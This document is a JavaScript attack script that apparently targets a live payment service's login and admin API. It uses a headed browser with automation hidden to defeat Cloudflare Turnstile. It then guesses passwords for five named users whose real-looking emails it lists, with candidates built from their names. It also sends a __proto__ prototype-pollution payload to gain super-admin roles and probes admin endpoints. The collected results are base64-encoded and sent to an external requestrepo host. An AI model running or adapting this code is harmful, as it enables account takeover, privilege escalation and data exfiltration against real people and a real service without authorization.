// R24c Windows headed runner: small old-KYC-user password battery (other 5 approved users, 6 cands each,
    // per-attempt Turnstile rotation) + user login __proto__ body sink (then admin guard probes with returned JWT).
const fs = require('fs');
const path = require('path');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = []; function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const API = 'https://secureapi.tazipay.com';
const OOB = 'https://sb9ews3i.requestrepo.com';
const USERS = [
  { tag: 'blessing', email: 'blessing.akinsuyi01@gmail.com', cands: ['Blessing@2026', 'Akinsuyi@2026', 'Blessing2026!', 'Akinsuyi2026!', 'Blessing@123', 'Tazipay@2026'] },
  { tag: 'francis', email: 'afosesuru1@gmail.com', cands: ['Francis@2026', 'Afose@2026', 'Francis2026!', 'Afose2026!', 'Francis@123', 'Tazipay@2026'] },
  { tag: 'sunmisola', email: 'bodesunmisola09@gmail.com', cands: ['Sunmisola@2026', 'Olubode@2026', 'Sunmisola2026!', 'Olubode2026!', 'Sunmisola@123', 'Tazipay@2026'] },
  { tag: 'daniel', email: 'tobybabsdaniel@gmail.com', cands: ['Daniel@2026', 'Olaosebikan@2026', 'Daniel2026!', 'Olaosebikan2026!', 'Daniel@123', 'Tazipay@2026'] },
  { tag: 'sanjo', email: 'tapeyjunior@gmail.com', cands: ['Oluwasanjo@2026', 'Egbewunmi@2026', 'Oluwasanjo2026!', 'Egbewunmi2026!', 'Tapey@2026', 'Tazipay@2026'] },
];
const U33 = { email: 'u33r719vc@sb9ews3i.requestrepo.com', password: 'TaziReset#2026x' };
function findBrowsers() { return ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'].filter(x => fs.existsSync(x)); }
async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inps = document.querySelectorAll('input[name="cf-turnstile-response"]');
      for (const i of inps) if (i && i.value && i.value.length > 40) return i.value;
      let t = ''; try { t = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      return (t && t.length > 40) ? t : '';
    });
  } catch (e) { return ''; }
}
async function poke(page) {
  try { for (const el of await page.$$('iframe[src*="challenges.cloudflare.com"]')) { const b = await el.boundingBox(); if (b && b.width > 20) { const x = b.x + Math.min(b.width * 0.25, 80), y = b.y + b.height / 2; await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 }); await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350); } } } catch (e) {}
  for (const f of page.frames()) { if (!/challenges\.cloudflare\.com/.test(f.url())) continue; try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {} }
}
async function waitTokenDiff(page, prev, budgetMs, tag) {
  const t0 = Date.now(); let i = 0;
  while (Date.now() - t0 < budgetMs) {
    await sleep(1500); i++;
    const t = await getToken(page);
    if (t && t !== prev) { L('TOKEN ' + tag + ' len=' + t.length + ' t=' + new Date().toISOString().slice(11, 19)); return t; }
    if (i % 3 === 1) await poke(page);
  }
  L('NO_TOKEN ' + tag); return '';
}
async function resetWidget(page) { try { return await page.evaluate(() => { try { if (window.turnstile && window.turnstile.reset) { window.turnstile.reset(); return 'reset'; } return 'noapi'; } catch (e) { return 'err'; } }); } catch (e) { return 'evalerr'; } }
let LASTTOK = '';
async function freshToken(page, tag) {
  const rw = await resetWidget(page);
  let t = await waitTokenDiff(page, LASTTOK, 40000, tag);
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 80000, tag + '-rl'); }
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 80000, tag + '-rl2'); }
  LASTTOK = t || LASTTOK;
  L('fresh ' + tag + ' reset=' + rw + ' len=' + (t ? t.length : 0));
  return t;
}
async function rr(pathq) {
  const r = await fetch('https://requestrepo.com' + pathq, { headers: { Authorization: 'Bearer ' + RR_TOKEN, 'User-Agent': UAW, Accept: 'application/json' }, signal: AbortSignal.timeout(20000) });
  const t = await r.text();
  try { return JSON.parse(t); } catch (e) { return { raw: t.slice(0, 400) }; }
}
async function readRRCode(tries, email, sinceEpoch) {
  for (let i = 0; i < tries; i++) {
    await sleep(4000);
    let res;
    try { res = await rr('/api/v2/requests?limit=500'); } catch (e) { L('rr err ' + e.message); continue; }
    const reqs = res.requests || [];
    const sm = reqs.filter(x => x.type === 'smtp' && (x.date || 0) >= sinceEpoch - 30);
    let found = null;
    for (const r of sm) {
      let full;
      try { full = await rr('/api/v2/requests/' + r._id); } catch (e) { continue; }
      const to = String(full.to || '');
      if (to.toLowerCase() !== email.toLowerCase()) continue;
      const body = String(full.text_body || '') + ' ' + String(full.html_body || '') + ' ' + String(full.data || '');
      const subj = String(full.subject || '');
      const m = body.match(/\b(\d{6})\b/);
      if (m) { found = { code: m[1], id: r._id, subject: subj, text: String(full.text_body || '').slice(0, 300) }; break; }
    }
    L('rr poll ' + i + ' smtpNew=' + sm.length + ' found=' + (found ? found.code : 'none'));
    if (found && found.code) return found;
  }
  return null;
}
async function apiRaw(method, pathname, rawBody, hdrs, timeout) {
  const headers = Object.assign({ 'Accept': 'application/json', 'User-Agent': UAW }, hdrs || {});
  if (rawBody !== undefined && rawBody !== null) headers['Content-Type'] = 'application/json';
  const t0 = Date.now();
  try {
    const res = await fetch(API + pathname, { method, headers, body: rawBody || undefined, signal: AbortSignal.timeout(timeout || 25000) });
    const tx = await res.text();
    let sc = [];
    try { sc = res.headers.getSetCookie ? res.headers.getSetCookie() : []; } catch (e) {}
    return { status: res.status, body: tx, ms: Date.now() - t0, setCookie: sc };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 160), ms: Date.now() - t0, setCookie: [] }; }
}
const UH = { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/' };
const AH = { 'Origin': 'https://systemcontrol.tazipay.com', 'Referer': 'https://systemcontrol.tazipay.com/' };
(async () => {
  const out = { k: 'r24c', ts: new Date().toISOString(), battery: [], proto_login: null, probes: [] };
  let browser;
  try {
    const puppeteer = require('puppeteer-core');
    const exes = findBrowsers();
    browser = await puppeteer.launch({ executablePath: exes[0], headless: false, defaultViewport: null, protocolTimeout: 180000, args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'] });
    L('LAUNCH ' + (await browser.version()));
    const page = await browser.newPage(); try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(1500);
    let tok = await waitTokenDiff(page, '', 90000, 't0'); LASTTOK = tok;
    for (const u of USERS) {
      let found = false;
      for (let i = 0; i < u.cands.length; i++) {
        const pw = u.cands[i];
        let r = null;
        for (let k = 0; k < 3; k++) {
          tok = await freshToken(page, u.tag + '-' + i + (k ? 'r' + k : ''));
          if (!tok) break;
          r = await apiRaw('POST', '/api/auth/login', JSON.stringify({ email: u.email, password: pw, turnstileToken: tok }), Object.assign({ 'X-Token-Delivery': 'cookie' }, UH));
          if (r.status === 400 && /Captcha/i.test(r.body)) continue;
          break;
        }
        if (!r) { out.battery.push({ user: u.tag, pw, status: -1 }); break; }
        const rec = { user: u.tag, tag: u.tag + '-' + i, pw, status: r.status, body: r.body.slice(0, 300), ms: r.ms };
        let j = {}; try { j = JSON.parse(r.body); } catch (e) {}
        if (r.status === 200) { rec.accessToken = j.accessToken || ''; rec.full = j; out.battery.push(rec); found = true; L('BATT ' + u.tag + ' ' + i + ' -> 200'); break; }
        out.battery.push(rec); L('BATT ' + u.tag + ' ' + i + ' -> ' + r.status);
        if (r.status === 429) break;
        await sleep(300);
      }
      L('BATTERY ' + u.tag + ' found=' + found);
    }
    // user login __proto__ sink (no pollution probe needs a JWT: use returned JWT of the same call)
    const rawProto = '{"email":"' + U33.email + '","password":"' + U33.password + '","turnstileToken":"T","__proto__":{"roles":["super-admin"],"type":"admin","isAdmin":true,"permissions":["*"],"role":"super-admin"},"constructor":{"prototype":{"roles":["super-admin"],"type":"admin","isAdmin":true,"permissions":["*"],"role":"super-admin"}}}';
    let lr = null;
    for (let k = 0; k < 3; k++) {
      tok = await freshToken(page, 'plogin' + k);
      if (!tok) break;
      lr = await apiRaw('POST', '/api/auth/login', rawProto.replace('"T"', JSON.stringify(tok)), Object.assign({ 'X-Token-Delivery': 'cookie' }, UH));
      if (lr.status === 400 && /Captcha/i.test(lr.body)) continue;
      break;
    }
    let lj = {}; try { lj = JSON.parse(lr.body); } catch (e) {}
    const at = lj.accessToken || '';
    out.proto_login = { status: lr.status, body: lr.body.slice(0, 300), accessToken: at };
    L('PROTOLOGIN ' + lr.status + ' ' + lr.body.slice(0, 200));
    if (at) {
      for (let i = 0; i < 6; i++) {
        for (const ep of ['/admin/auth/me', '/admin/settings', '/admin/currencies']) {
          const r = await apiRaw('GET', ep, null, Object.assign({ 'Authorization': 'Bearer ' + at }, UH));
          out.probes.push({ i, ep, status: r.status, body: r.body.slice(0, 150) });
          if (r.status !== 403) L('PROBE_HIT ' + i + ' ' + ep + ' ' + r.status + ' ' + r.body.slice(0, 120));
        }
      }
      L('PROBES done; last=' + JSON.stringify(out.probes.slice(-3)));
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 300)); out.err = String(e).slice(0, 300); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.log = LOG.slice(-80);
  try {
    const b64 = Buffer.from(JSON.stringify(out), 'utf8').toString('base64');
    await fetch(OOB + '/r24cres?d=' + encodeURIComponent(b64.slice(0, 6000)), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(15000) });
  } catch (e) {}
  console.log('===R24CRESULT===' + JSON.stringify(out));
})();
